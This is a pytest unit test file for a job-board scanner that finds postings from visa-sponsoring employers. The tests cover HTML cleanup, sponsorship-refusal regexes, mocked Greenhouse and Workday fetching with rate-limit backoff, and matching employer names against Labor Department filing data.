"""Unit tests for the pieces of sponsorscan.py that do not need a database.

The end-to-end load/report/discover flow is covered by selftest.py.
"""

import json

import pytest
import requests

import sponsorscan as ss


# ----------------------------------------------------------- html_to_text

def test_greenhouse_escaped_markup_becomes_prose():
    """Greenhouse returns HTML inside an escaped JSON string.

    Filters run on prose, so the markup and the entities both have to go.
    """
    raw = "&lt;p&gt;We don&#39;t sponsor visas.&lt;/p&gt;"
    assert ss.html_to_text(raw) == "We don't sponsor visas."


def test_block_tags_become_line_breaks():
    text = ss.html_to_text("<li>No clearance needed</li><li>We sponsor</li>")
    assert "\n" in text
    assert "No clearance needed" in text


def test_html_to_text_handles_empty_input():
    assert ss.html_to_text(None) == ""
    assert ss.html_to_text("") == ""


def test_disqualifier_survives_markup_round_trip():
    raw = "&lt;p&gt;We are &lt;b&gt;unable to&lt;/b&gt; sponsor visas.&lt;/p&gt;"
    blob = ss.html_to_text(raw)
    assert any(p.search(blob) for p in ss.DISQ_RE)


# --------------------------------------------------------- disqualifiers

def test_negation_does_not_leak_across_a_clause():
    """A negation before a semicolon must not attach to a later "sponsor"."""
    blob = "There is no cost to relocate; we sponsor visas for the right candidate."
    assert not any(p.search(blob) for p in ss.DISQ_RE)


@pytest.mark.parametrize("blob", [
    "We do not offer visa sponsorship.",
    "This role is not eligible for sponsorship.",
    "We are unable to sponsor at this time.",
    "Applicants must be a US citizen.",
    "This position requires an active security clearance.",
])
def test_real_refusals_still_match(blob):
    assert any(p.search(blob) for p in ss.DISQ_RE)


# ---------------------------------------------------------------- probing

class _Response:
    def __init__(self, status_code, payload=None, bad_json=False):
        self.status_code = status_code
        self._payload = payload
        self._bad_json = bad_json

    def json(self):
        if self._bad_json:
            raise ValueError("not json")
        return self._payload


def test_missing_board_is_cached_as_a_definite_miss(monkeypatch):
    monkeypatch.setattr(requests, "get", lambda *a, **k: _Response(404))
    assert ss.probe("greenhouse", "nope") == (False, 0)


@pytest.mark.parametrize("status", [429, 500, 502, 503])
def test_transient_failures_are_not_a_miss(monkeypatch, status):
    """A rate limit says nothing about the slug.

    Recording it as a miss would write the employer off until the database is
    rebuilt, so probe reports None and discover leaves it uncached.
    """
    monkeypatch.setattr(requests, "get", lambda *a, **k: _Response(status))
    assert ss.probe("greenhouse", "acme") == (None, 0)


def test_network_errors_are_not_a_miss(monkeypatch):
    def boom(*a, **k):
        raise requests.Timeout("too slow")

    monkeypatch.setattr(requests, "get", boom)
    assert ss.probe("lever", "acme") == (None, 0)


def test_live_board_reports_its_job_count(monkeypatch):
    payload = {"jobs": [{"id": 1}, {"id": 2}]}
    monkeypatch.setattr(requests, "get", lambda *a, **k: _Response(200, payload))
    assert ss.probe("greenhouse", "acme") == (True, 2)


def test_empty_board_still_counts_as_real(monkeypatch):
    monkeypatch.setattr(requests, "get", lambda *a, **k: _Response(200, {"jobs": []}))
    assert ss.probe("ashby", "acme") == (True, 0)


def test_non_json_response_is_a_miss(monkeypatch):
    monkeypatch.setattr(requests, "get",
                        lambda *a, **k: _Response(200, bad_json=True))
    assert ss.probe("greenhouse", "acme") == (False, 0)


# ------------------------------------------------------------ normalizing

@pytest.mark.parametrize("name", ["Google LLC", "GOOGLE INC.", "Google, Inc"])
def test_corporate_suffixes_collapse(name):
    assert ss.norm_employer(name) == "google"


def test_ampersand_and_the_word_and_normalize_alike():
    """"&" expands to "and", which is then dropped as filler, so both agree."""
    assert ss.norm_employer("Smith & Wesson") == "smith wesson"
    assert ss.norm_employer("Smith and Wesson") == "smith wesson"


# --------------------------------------------------------- employer match

def test_exact_match_scores_100():
    index = {"databricks": {}}
    assert ss.match_employer("databricks", index, ["databricks"], 90) == ("databricks", 100)


def test_zero_cutoff_disables_fuzzy_matching():
    index = {"maplebear": {}}
    assert ss.match_employer("instacart", index, ["maplebear"], 0) == (None, 0)


@pytest.mark.skipif(not ss.HAVE_RAPIDFUZZ, reason="rapidfuzz not installed")
def test_fuzzy_match_below_cutoff_is_rejected():
    index = {"maplebear": {}}
    key, score = ss.match_employer("totally different", index, ["maplebear"], 90)
    assert key is None


# ------------------------------------------------------------- fetch-jobs

def test_fetch_records_boards_that_answered(monkeypatch, tmp_path):
    import argparse
    import sqlite3

    def empty_board(slug):
        return []

    def dead_board(slug):
        raise requests.ConnectionError("down")

    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    monkeypatch.setattr(ss, "FETCHERS", {"greenhouse": empty_board, "lever": dead_board})
    companies = tmp_path / "companies.yaml"
    companies.write_text(
        "companies:\n"
        "  greenhouse:\n    - {slug: stripe, name: Stripe}\n"
        "  lever:\n    - {slug: plaid, name: Plaid}\n", encoding="utf-8")

    ss.cmd_fetch_jobs(argparse.Namespace(companies=str(companies), replace=True, delay=0,
                                          workday_days=3))

    con = sqlite3.connect(tmp_path / "t.db")
    fetched = {r[0] for r in con.execute("SELECT company_norm FROM fetched_companies")}
    con.close()
    assert fetched == {"stripe"}, "a board that failed must not count as tracked"


# ------------------------------------------------------------ feeds, removed
#
# SpeedyApply's lists had no posting text, so none of the requirement checks
# could run on their rows. A companies.yaml that still has the section keeps
# working, and rows a feed stored before are cleared.

def test_leftover_feeds_section_is_ignored_with_a_note(monkeypatch, tmp_path, capsys):
    import argparse
    import sqlite3

    def board(slug):
        return [{"job_key": "greenhouse:stripe:9", "source": "greenhouse",
                 "title": "Backend Engineer", "location": "Seattle, WA",
                 "url": "https://job-boards.greenhouse.io/stripe/jobs/9",
                 "posted": "2024-10-04", "description": "Python."}]

    def no_network(*args, **kwargs):
        raise AssertionError("a feed was fetched")

    monkeypatch.setattr(ss.requests, "get", no_network)
    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    monkeypatch.setattr(ss, "FETCHERS", {"greenhouse": board})
    con = ss.connect()
    con.execute("INSERT INTO jobs (job_key, source, company, title) VALUES "
                "('speedyapply:x', 'speedyapply', 'Globex', 'Data Engineer Intern')")
    con.commit()
    con.close()
    companies = tmp_path / "companies.yaml"
    companies.write_text(
        "companies:\n  greenhouse:\n    - {slug: stripe, name: Stripe}\n"
        "feeds:\n  speedyapply:\n    - o/r/README.md\n", encoding="utf-8")

    ss.cmd_fetch_jobs(argparse.Namespace(companies=str(companies), replace=False, delay=0,
                                          workday_days=3))

    assert "no longer supported" in capsys.readouterr().out
    con = sqlite3.connect(tmp_path / "t.db")
    sources = [r[0] for r in con.execute("SELECT source FROM jobs")]
    failures = con.execute("SELECT COUNT(*) FROM fetch_failures").fetchone()[0]
    con.close()
    assert sources == ["greenhouse"]
    assert failures == 0


# ---------------------------------------------------------------- workday

@pytest.mark.parametrize("text, days", [
    ("Posted Today", 0), ("Posted Yesterday", 1), ("Posted 5 Days Ago", 5),
    ("Posted 30+ Days Ago", 30), ("", None), ("Recently", None)])
def test_workday_posted_age(text, days):
    assert ss.workday_age_days(text) == days


class _FakeWorkday:
    """A tenant with 25 listed jobs, served 20 per page like the real API."""

    def __init__(self, ages, broken=()):
        self.ages = ages
        self.broken = set(broken)
        self.detail_calls = []

    def _response(self, payload, status=200):
        r = requests.Response()
        r.status_code = status
        r._content = json.dumps(payload).encode()
        return r

    def post(self, url, json=None, **kwargs):
        start = json["offset"]
        page = [{"title": f"Engineer {i}", "externalPath": f"/job/Place/Engineer_R{i}",
                 "postedOn": text}
                for i, text in list(enumerate(self.ages))[start:start + json["limit"]]]
        return self._response({"total": len(self.ages), "jobPostings": page})

    def get(self, url, **kwargs):
        i = int(url.rsplit("_R", 1)[1])
        self.detail_calls.append(i)
        if i in self.broken:
            return self._response({}, status=500)
        return self._response({"jobPostingInfo": {
            "title": f"Engineer {i}", "jobReqId": f"R{i}",
            "jobDescription": "<p>Build <b>things</b>.</p>",
            "location": "San Jose", "additionalLocations": ["Austin"],
            "country": {"descriptor": "United States of America"},
            "startDate": "2026-09-27",
            "externalUrl": f"https://acme.wd5.myworkdayjobs.com/Ext/job/Place/Engineer_R{i}",
        }})


def _install(monkeypatch, fake):
    monkeypatch.setattr(requests, "post", fake.post)
    monkeypatch.setattr(requests, "get", fake.get)
    monkeypatch.setattr(ss, "WORKDAY_DETAIL_DELAY", 0)


def test_workday_fetches_details_only_for_recent_jobs(monkeypatch):
    ages = ["Posted Today"] * 3 + ["Posted 10 Days Ago"] * 20 + ["Posted Yesterday"] * 2
    fake = _FakeWorkday(ages)
    _install(monkeypatch, fake)

    jobs = ss.fetch_workday("acme/wd5/Ext", max_age_days=3)

    assert sorted(fake.detail_calls) == [0, 1, 2, 23, 24], "paged past page one"
    job = next(j for j in jobs if j["job_key"] == "workday:acme/wd5/Ext:R0")
    assert job["source"] == "workday"
    assert job["posted"] == "2026-09-27"
    assert job["description"].startswith("Build things")
    assert job["url"].endswith("/Engineer_R0")
    assert job["location"] == "San Jose; Austin, United States of America"


def test_workday_skips_a_job_whose_detail_fails(monkeypatch):
    fake = _FakeWorkday(["Posted Today"] * 3, broken={1})
    _install(monkeypatch, fake)
    keys = {j["job_key"] for j in ss.fetch_workday("acme/wd5/Ext", max_age_days=3)}
    assert keys == {"workday:acme/wd5/Ext:R0", "workday:acme/wd5/Ext:R2"}


def test_workday_board_fails_when_every_detail_fails(monkeypatch):
    fake = _FakeWorkday(["Posted Today"] * 2, broken={0, 1})
    _install(monkeypatch, fake)
    with pytest.raises(requests.HTTPError):
        ss.fetch_workday("acme/wd5/Ext", max_age_days=3)


def test_workday_slug_must_have_three_parts():
    with pytest.raises(ValueError, match="tenant/wdN/site"):
        ss.fetch_workday("adobe", max_age_days=3)


def test_fetch_passes_the_workday_window(monkeypatch, tmp_path):
    import argparse
    seen = {}

    def fake_workday(slug, max_age_days):
        seen[slug] = max_age_days
        return []

    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    monkeypatch.setattr(ss, "FETCHERS", {"workday": fake_workday})
    companies = tmp_path / "companies.yaml"
    companies.write_text("companies:\n  workday:\n"
                         "    - {slug: adobe/wd5/ext, name: Adobe}\n", encoding="utf-8")

    ss.cmd_fetch_jobs(argparse.Namespace(
        companies=str(companies), replace=True, delay=0, workday_days=7))
    assert seen == {"adobe/wd5/ext": 7}


def _refusal(status=429):
    r = requests.Response()
    r.status_code = status
    return requests.HTTPError(f"{status} Client Error", response=r)


FOUR_WORKDAY_BOARDS = ("companies:\n  workday:\n"
                       + "".join(f"    - {{slug: t{i}/wd1/s, name: T{i}}}\n" for i in range(4))
                       + "  greenhouse:\n    - {slug: acme, name: Acme}\n")


def _fetch_all(monkeypatch, tmp_path, workday):
    """Run fetch-jobs over FOUR_WORKDAY_BOARDS; returns ({board: error}, fetched employers)."""
    import argparse
    import sqlite3
    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    monkeypatch.setattr(ss, "FETCHERS", {"workday": workday, "greenhouse": lambda slug: []})
    companies = tmp_path / "companies.yaml"
    companies.write_text(FOUR_WORKDAY_BOARDS, encoding="utf-8")
    ss.cmd_fetch_jobs(argparse.Namespace(
        companies=str(companies), replace=True, delay=0, workday_days=2))
    con = sqlite3.connect(tmp_path / "t.db")
    failures = dict(con.execute("SELECT board, error FROM fetch_failures"))
    fetched = {row[0] for row in con.execute("SELECT * FROM fetched_companies")}
    con.close()
    return failures, fetched


def test_fetch_skips_the_rest_of_workday_after_two_refusals_in_a_row(monkeypatch, tmp_path, capsys):
    called = []

    def refusing(slug, max_age_days):
        called.append(slug)
        raise _refusal()

    failures, fetched = _fetch_all(monkeypatch, tmp_path, refusing)
    assert called == ["t0/wd1/s", "t1/wd1/s"]
    assert set(failures) == {f"workday/t{i}/wd1/s" for i in range(4)}
    assert "skipped" in failures["workday/t3/wd1/s"].lower()
    assert "acme" in fetched, "other providers still fetch"
    assert "Workday refused" in capsys.readouterr().out


def test_fetch_keeps_trying_workday_after_a_single_refusal(monkeypatch, tmp_path):
    called = []

    def refuses_t0_and_t2(slug, max_age_days):
        called.append(slug)
        if slug in ("t0/wd1/s", "t2/wd1/s"):
            raise _refusal()
        return []

    failures, _ = _fetch_all(monkeypatch, tmp_path, refuses_t0_and_t2)
    assert called == [f"t{i}/wd1/s" for i in range(4)], "a success in between resets the count"
    assert set(failures) == {"workday/t0/wd1/s", "workday/t2/wd1/s"}


def test_fetch_does_not_skip_workday_for_other_errors(monkeypatch, tmp_path):
    called = []

    def missing(slug, max_age_days):
        called.append(slug)
        raise _refusal(404)

    _fetch_all(monkeypatch, tmp_path, missing)
    assert called == [f"t{i}/wd1/s" for i in range(4)]


def test_workday_job_listed_twice_is_fetched_once(monkeypatch):
    fake = _FakeWorkday(["Posted Today"] * 25)
    real_post = fake.post

    def post_with_repeat(url, json=None, **kwargs):
        r = real_post(url, json=json, **kwargs)
        if json["offset"] == 20:  # unstable ordering repeats a job from page one
            body = r.json()
            body["jobPostings"].append({"title": "Engineer 0", "postedOn": "Posted Today",
                                        "externalPath": "/job/Place/Engineer_R0"})
            r._content = __import__("json").dumps(body).encode()
        return r

    fake.post = post_with_repeat
    _install(monkeypatch, fake)
    ss.fetch_workday("acme/wd5/Ext", max_age_days=3)
    assert sorted(fake.detail_calls) == list(range(25))


def test_workday_board_fails_when_a_list_page_fails(monkeypatch):
    fake = _FakeWorkday(["Posted Today"] * 45)
    real_post = fake.post

    def flaky_post(url, json=None, **kwargs):
        if json["offset"] == 20:
            return fake._response({}, status=503)
        return real_post(url, json=json, **kwargs)

    fake.post = flaky_post
    _install(monkeypatch, fake)
    with pytest.raises(requests.HTTPError):
        ss.fetch_workday("acme/wd5/Ext", max_age_days=3)


@pytest.fixture
def slept(monkeypatch):
    """The waits fetch_workday asked for, without waiting."""
    waits = []
    monkeypatch.setattr(ss.time, "sleep", lambda seconds: waits.append(seconds) if seconds else None)
    return waits


def _too_many(fake, retry_after=None):
    r = fake._response({}, status=429)
    if retry_after is not None:
        r.headers["Retry-After"] = str(retry_after)
    return r


def test_workday_waits_out_a_rate_limit_on_a_list_page(monkeypatch, slept):
    fake = _FakeWorkday(["Posted Today"] * 45)
    real_post, refusals = fake.post, {"left": 2}

    def busy_post(url, json=None, **kwargs):
        if json["offset"] == 20 and refusals["left"]:
            refusals["left"] -= 1
            return _too_many(fake)
        return real_post(url, json=json, **kwargs)

    fake.post = busy_post
    _install(monkeypatch, fake)
    assert len(ss.fetch_workday("acme/wd5/Ext", max_age_days=3)) == 45
    assert slept == list(ss.WORKDAY_BACKOFF[:2])


def test_workday_waits_out_a_rate_limit_on_a_detail(monkeypatch, slept):
    fake = _FakeWorkday(["Posted Today"] * 2)
    real_get, refusals = fake.get, {"left": 1}

    def busy_get(url, **kwargs):
        if url.endswith("_R1") and refusals["left"]:
            refusals["left"] -= 1
            return _too_many(fake)
        return real_get(url, **kwargs)

    fake.get = busy_get
    _install(monkeypatch, fake)
    keys = {j["job_key"] for j in ss.fetch_workday("acme/wd5/Ext", max_age_days=3)}
    assert keys == {"workday:acme/wd5/Ext:R0", "workday:acme/wd5/Ext:R1"}


@pytest.mark.parametrize("header, wait", [("7", 7), ("3600", ss.WORKDAY_MAX_WAIT),
                                          ("Fri, 27 Nov 2026 10:00:00 GMT", ss.WORKDAY_BACKOFF[0])])
def test_workday_waits_as_long_as_the_server_asks_within_a_cap(monkeypatch, slept, header, wait):
    fake = _FakeWorkday(["Posted Today"])
    real_post, refusals = fake.post, {"left": 1}

    def busy_post(url, json=None, **kwargs):
        if refusals["left"]:
            refusals["left"] -= 1
            return _too_many(fake, retry_after=header)
        return real_post(url, json=json, **kwargs)

    fake.post = busy_post
    _install(monkeypatch, fake)
    ss.fetch_workday("acme/wd5/Ext", max_age_days=3)
    assert slept == [wait]


def test_workday_board_fails_when_it_keeps_refusing(monkeypatch, slept):
    fake = _FakeWorkday(["Posted Today"])
    calls = []

    def refusing_post(url, json=None, **kwargs):
        calls.append(json["offset"])
        return _too_many(fake)

    fake.post = refusing_post
    _install(monkeypatch, fake)
    with pytest.raises(requests.HTTPError, match="429"):
        ss.fetch_workday("acme/wd5/Ext", max_age_days=3)
    assert len(calls) == len(ss.WORKDAY_BACKOFF) + 1
    assert slept == list(ss.WORKDAY_BACKOFF)


@pytest.mark.parametrize("error, says, never", [
    ("404 Client Error: Not Found", "slug", None),
    ("429 Client Error: Too Many Requests", "slow down", "slug"),
    ("HTTPSConnectionPool: Read timed out", "temporary", "slug"),
])
def test_fetch_summary_names_the_likely_cause(monkeypatch, tmp_path, capsys, error, says, never):
    import argparse

    def failing(slug):
        raise RuntimeError(error)

    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    monkeypatch.setattr(ss, "FETCHERS", {"greenhouse": failing})
    companies = tmp_path / "companies.yaml"
    companies.write_text("companies:\n  greenhouse:\n    - {slug: acme, name: Acme}\n", encoding="utf-8")
    ss.cmd_fetch_jobs(argparse.Namespace(companies=str(companies), replace=True, delay=0, workday_days=2))
    out = capsys.readouterr().out
    assert says in out
    assert never is None or never not in out


def test_default_companies_is_the_shipped_list_without_a_local_one(tmp_path, monkeypatch):
    from pathlib import Path
    monkeypatch.chdir(tmp_path)
    shipped = Path(ss.__file__).resolve().parent / "companies.yaml"
    assert ss.default_companies() == str(shipped)
    (tmp_path / "companies.yaml").write_text("companies: {}\n", encoding="utf-8")
    assert ss.default_companies() == "companies.yaml"


def test_discover_extends_the_shipped_list_when_out_is_missing(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    base = ss.discover_base("companies.yaml", merge=True)
    assert any(entry["slug"] == "stripe" for entry in base["greenhouse"])


def test_discover_starts_a_new_custom_list_empty(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    assert ss.discover_base("my_companies.yaml", merge=True) == {}


def test_discover_adds_to_out_when_it_exists(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    (tmp_path / "companies.yaml").write_text("companies:\n  lever:\n    - {slug: acme}\n",
                                             encoding="utf-8")
    assert ss.discover_base("companies.yaml", merge=True) == {"lever": [{"slug": "acme"}]}
    assert ss.discover_base("companies.yaml", merge=False) == {}


# ------------------------------------------------- fetch-jobs, some providers
#
# The website's list is built in two halves: GitHub's servers fetch every board
# but Workday, which refuses them, and a home computer fetches Workday alone.

@pytest.mark.parametrize("only, skip, fetched", [
    (None, None, ["greenhouse/acme", "workday/acme/wd1/ext"]),
    ("workday", None, ["workday/acme/wd1/ext"]),
    (None, "workday", ["greenhouse/acme"]),
    ("greenhouse,workday", "workday", ["greenhouse/acme"]),
])
def test_fetch_jobs_can_take_or_leave_providers(monkeypatch, tmp_path, only, skip, fetched):
    import argparse
    calls = []
    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    monkeypatch.setitem(ss.FETCHERS, "greenhouse", lambda slug, **k: calls.append(f"greenhouse/{slug}") or [])
    monkeypatch.setitem(ss.FETCHERS, "workday", lambda slug, **k: calls.append(f"workday/{slug}") or [])
    companies = tmp_path / "companies.yaml"
    companies.write_text("companies:\n  greenhouse:\n    - {slug: acme}\n"
                         "  workday:\n    - {slug: acme/wd1/ext}\n", encoding="utf-8")
    ss.cmd_fetch_jobs(argparse.Namespace(companies=str(companies), replace=True, delay=0,
                                         workday_days=2, providers=only, skip_providers=skip))
    assert calls == fetched


# ----------------------------------------------------- fetch-jobs --replace

@pytest.fixture
def replace_fetch(monkeypatch, tmp_path):
    """fetch(yaml, boards, **flags) runs fetch-jobs --replace. boards maps
    "provider/slug" to posting IDs, or to an exception. Returns stored job keys."""
    import argparse
    import sqlite3
    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))

    def fetch(companies, boards, providers=None, skip=None):
        def fetcher(provider):
            def read(slug, max_age_days=None):
                found = boards[f"{provider}/{slug}"]
                if isinstance(found, Exception):
                    raise found
                return [{"job_key": f"{provider}:{slug}:{i}", "source": provider, "title": "Engineer",
                         "location": "", "url": "", "posted": "", "description": ""} for i in found]
            return read
        monkeypatch.setattr(ss, "FETCHERS", {p: fetcher(p) for p in ("greenhouse", "workday")})
        path = tmp_path / "companies.yaml"
        path.write_text(companies, encoding="utf-8")
        ss.cmd_fetch_jobs(argparse.Namespace(companies=str(path), replace=True, delay=0,
                                             workday_days=2, providers=providers, skip_providers=skip))
        con = sqlite3.connect(tmp_path / "t.db")
        keys = {row[0] for row in con.execute("SELECT job_key FROM jobs")}
        fetch.failures = {row[0] for row in con.execute("SELECT board FROM fetch_failures")}
        con.close()
        return keys
    return fetch


ACME_AND_GLOBEX = ("companies:\n  greenhouse:\n    - {slug: acme, name: Acme}\n"
                   "  workday:\n    - {slug: globex, name: Globex}\n")


def test_replace_clears_only_the_providers_fetched(replace_fetch):
    replace_fetch(ACME_AND_GLOBEX, {"greenhouse/acme": [1], "workday/globex": [1]})
    assert replace_fetch(ACME_AND_GLOBEX, {"workday/globex": [2]}, providers="workday") == {
        "greenhouse:acme:1", "workday:globex:2"}
    assert replace_fetch(ACME_AND_GLOBEX, {"greenhouse/acme": [3]}, skip="workday") == {
        "greenhouse:acme:3", "workday:globex:2"}


def test_replace_keeps_the_postings_of_a_board_that_fails(replace_fetch):
    replace_fetch(ACME_AND_GLOBEX, {"greenhouse/acme": [1], "workday/globex": [1]})
    assert replace_fetch(ACME_AND_GLOBEX, {"greenhouse/acme": [2],
                                           "workday/globex": ss.WorkdayTooSlow("too slow")}) == {
        "greenhouse:acme:2", "workday:globex:1"}
    assert replace_fetch.failures == {"workday/globex"}


def test_replace_forgets_employers_removed_from_the_list(replace_fetch):
    replace_fetch(ACME_AND_GLOBEX, {"greenhouse/acme": [1], "workday/globex": _refusal()})
    only_acme = "companies:\n  greenhouse:\n    - {slug: initech, name: Initech}\n"
    assert replace_fetch(only_acme, {"greenhouse/initech": [1]}) == {"greenhouse:initech:1"}
    assert replace_fetch.failures == set()


def test_replace_waits_for_all_of_an_employers_boards(replace_fetch):
    two = ("companies:\n  greenhouse:\n    - {slug: acme, name: Acme}\n"
           "    - {slug: acmelabs, name: Acme}\n")
    replace_fetch(two, {"greenhouse/acme": [1], "greenhouse/acmelabs": [1]})
    assert replace_fetch(two, {"greenhouse/acme": [2], "greenhouse/acmelabs": _refusal()}) >= {
        "greenhouse:acme:2", "greenhouse:acmelabs:1"}
    assert replace_fetch(two, {"greenhouse/acme": [3], "greenhouse/acmelabs": [3]}) == {
        "greenhouse:acme:3", "greenhouse:acmelabs:3"}


@pytest.mark.parametrize("slow", ["post", "get"])
def test_a_workday_board_past_its_time_limit_fails(monkeypatch, slow):
    clock = [0.0]
    fake = _FakeWorkday(["Posted Today"] * 200)
    _install(monkeypatch, fake)
    monkeypatch.setattr(ss.time, "monotonic", lambda: clock[0])
    answer, calls = getattr(fake, slow), []

    def slowly(*args, **kwargs):
        calls.append(1)
        clock[0] += 200
        return answer(*args, **kwargs)

    monkeypatch.setattr(requests, slow, slowly)
    with pytest.raises(ss.WorkdayTooSlow, match="10 minutes"):
        ss.fetch_workday("acme/wd5/Ext", max_age_days=3)
    assert len(calls) < 6, "no more requests once the limit has passed"


# --------------------------------------------------------- senior titles

@pytest.mark.parametrize("title, senior", [
    ("Senior Software Engineer", True),
    ("Senior Associate", True),
    ("Program Manager Intern", False),
    ("Software Engineer", False),
    # "Dir" is how some boards shorten Director (Amazon: "Dir, Software Delivery...").
    ("Dir, Software Delivery and Business Operations", True),
    ("Dir. of Engineering", True),
    ("Direct Hire Software Engineer", False),
])
def test_is_senior_title(title, senior):
    assert ss.is_senior_title(title) is senior


# ------------------------------------------------------------- greenhouse

def _greenhouse(monkeypatch, job):
    r = requests.Response()
    r.status_code = 200
    r._content = json.dumps({"jobs": [{"id": 1, "title": "Engineer", **job}]}).encode()
    monkeypatch.setattr(requests, "get", lambda *a, **k: r)
    return ss.fetch_greenhouse("acme")[0]


def test_greenhouse_posted_is_first_publication(monkeypatch):
    """Employers bulk-touch their boards, which bumps updated_at on every job;
    a 2023 posting would otherwise read as posted this week."""
    job = _greenhouse(monkeypatch, {"first_published": "2023-12-12T05:19:55-05:00",
                                    "updated_at": "2026-09-21T13:22:12-04:00"})
    assert job["posted"] == "2023-12-12"


def test_greenhouse_falls_back_to_updated_at(monkeypatch):
    job = _greenhouse(monkeypatch, {"updated_at": "2026-09-21T13:22:12-04:00"})
    assert job["posted"] == "2026-09-21"


def test_fetch_records_failed_boards(monkeypatch, tmp_path):
    import argparse
    import sqlite3

    def dead_board(slug):
        raise requests.ConnectionError("connection refused")

    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    monkeypatch.setattr(ss, "FETCHERS", {"lever": dead_board})
    companies = tmp_path / "companies.yaml"
    companies.write_text("companies:\n  lever:\n    - {slug: plaid, name: Plaid}\n",
                         encoding="utf-8")

    ss.cmd_fetch_jobs(argparse.Namespace(
        companies=str(companies), replace=True, delay=0, workday_days=2))

    con = sqlite3.connect(tmp_path / "t.db")
    rows = con.execute("SELECT board, error FROM fetch_failures").fetchall()
    con.close()
    assert rows == [("lever/plaid", "connection refused")]


# --------------------------------------------------------------- load-lca
#
# The example workflow keeps a cached database and only refreshes it. When the
# DOL site blocks the runner, the cached employers must survive the attempt.

def _db_with_employer(monkeypatch, tmp_path):
    import sqlite3
    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    con = ss.connect()
    con.execute("INSERT INTO employers (employer_norm, certified) VALUES ('acme', 5)")
    con.commit()
    con.close()
    return lambda: sqlite3.connect(tmp_path / "t.db").execute(
        "SELECT COUNT(*) FROM employers").fetchone()[0]


def _blocked(*a, **k):
    r = requests.Response()
    r.status_code = 403
    r.url = "https://www.dol.gov/"
    r.raw = __import__("io").BytesIO(b"")
    return r


def test_blocked_dol_site_keeps_cached_employers(monkeypatch, tmp_path):
    import argparse
    count = _db_with_employer(monkeypatch, tmp_path)
    monkeypatch.setattr(requests, "get", _blocked)
    with pytest.raises(SystemExit):
        ss.cmd_load_lca(argparse.Namespace(path=None, latest=True, replace=True))
    assert count() == 1


def test_failed_download_exits_cleanly_and_keeps_employers(monkeypatch, tmp_path):
    import argparse
    count = _db_with_employer(monkeypatch, tmp_path)
    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr(requests, "get", _blocked)
    with pytest.raises(SystemExit, match="Could not download"):
        ss.cmd_load_lca(argparse.Namespace(
            path=["https://example.com/LCA_Disclosure_Data_FY2026_Q3.xlsx"],
            latest=False, replace=True))
    assert count() == 1


# ------------------------------------------------------- workday discovery
#
# Workday answers 422 for an unknown tenant or the wrong data center, 404 for
# the right tenant and data center with the wrong site, and 200 for a hit.

def _workday_server(monkeypatch, tenant, wd, site, total=7, other=None):
    def post(url, json=None, **kwargs):
        host, path = url.split("//", 1)[1].split("/", 1)
        t, w = host.split(".")[:2]
        s = path.split("/")[3]
        r = requests.Response()
        if other is not None:
            r.status_code = other
        elif t != tenant or w != wd:
            r.status_code = 422
        elif s != site:
            r.status_code = 404
        else:
            r.status_code = 200
        r._content = __import__("json").dumps({"total": total, "jobPostings": []}).encode()
        return r
    monkeypatch.setattr(requests, "post", post)


def test_workday_board_found_on_a_later_data_center(monkeypatch):
    _workday_server(monkeypatch, "acme", "wd12", "careers")
    assert ss.find_workday_board("acme", "Acme Corp") == (True, "acme/wd12/careers", 7)


def test_workday_site_built_from_the_employer_name(monkeypatch):
    _workday_server(monkeypatch, "capitalone", "wd12", "capital_one")
    ok, slug, _ = ss.find_workday_board("capitalone", "Capital One Services")
    assert (ok, slug) == (True, "capitalone/wd12/capital_one")


def test_workday_tenant_found_without_its_site(monkeypatch):
    _workday_server(monkeypatch, "acme", "wd5", "somethingbespoke")
    assert ss.find_workday_board("acme", "Acme") == (False, "acme/wd5", 0)


def test_workday_unknown_tenant_is_a_definite_miss(monkeypatch):
    _workday_server(monkeypatch, "someoneelse", "wd1", "external")
    assert ss.find_workday_board("acme", "Acme") == (False, None, 0)


@pytest.mark.parametrize("status", [429, 500, 503])
def test_workday_transient_errors_are_not_a_miss(monkeypatch, status):
    _workday_server(monkeypatch, "acme", "wd1", "external", other=status)
    assert ss.find_workday_board("acme", "Acme") == (None, None, 0)


# ------------------------------------------------------- employer matching
#
# Shapes from real DOL data: a brand-named stub filer next to the legal entity
# that does the company's actual filing.

def _index(**certified):
    return {name.replace("_", " "): {"certified": n} for name, n in certified.items()}


def test_brand_name_resolves_to_the_heavier_filer_not_a_same_name_stub():
    index = _index(amazon=2, amazon_com_services=92132)
    assert ss.match_employer("amazon", index, list(index), 90)[0] == "amazon com services"


@pytest.mark.parametrize("order", [1, -1])
def test_match_does_not_depend_on_row_order(order):
    index = _index(meta_4=0, meta_platforms=38117)
    keys = list(index)[::order]
    assert ss.match_employer("meta", index, keys, 90)[0] == "meta platforms"


def test_exact_name_beats_a_heavier_near_miss():
    index = _index(databricks=120, databrick_solutions=5000)
    assert ss.match_employer("databricks", index, list(index), 90) == ("databricks", 100)


def test_fetch_stores_the_lca_name_beside_the_display_name(monkeypatch, tmp_path):
    import argparse
    import sqlite3

    def board(slug):
        return [{"job_key": "greenhouse:instacart:1", "source": "greenhouse",
                 "title": "Software Engineer", "location": "San Francisco, CA",
                 "url": "https://instacart.careers/job/?gh_jid=1",
                 "posted": "2024-10-04", "description": "Python."}]

    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    monkeypatch.setattr(ss, "FETCHERS", {"greenhouse": board})
    companies = tmp_path / "companies.yaml"
    companies.write_text(
        "companies:\n  greenhouse:\n"
        "    - {slug: instacart, name: Instacart, lca_name: Maplebear}\n",
        encoding="utf-8")
    ss.cmd_fetch_jobs(argparse.Namespace(companies=str(companies), replace=True, delay=0,
                                          workday_days=3))

    con = sqlite3.connect(tmp_path / "t.db")
    row = con.execute("SELECT company, company_norm, lca_name FROM jobs").fetchone()
    con.close()
    assert row == ("Instacart", "instacart", "Maplebear")


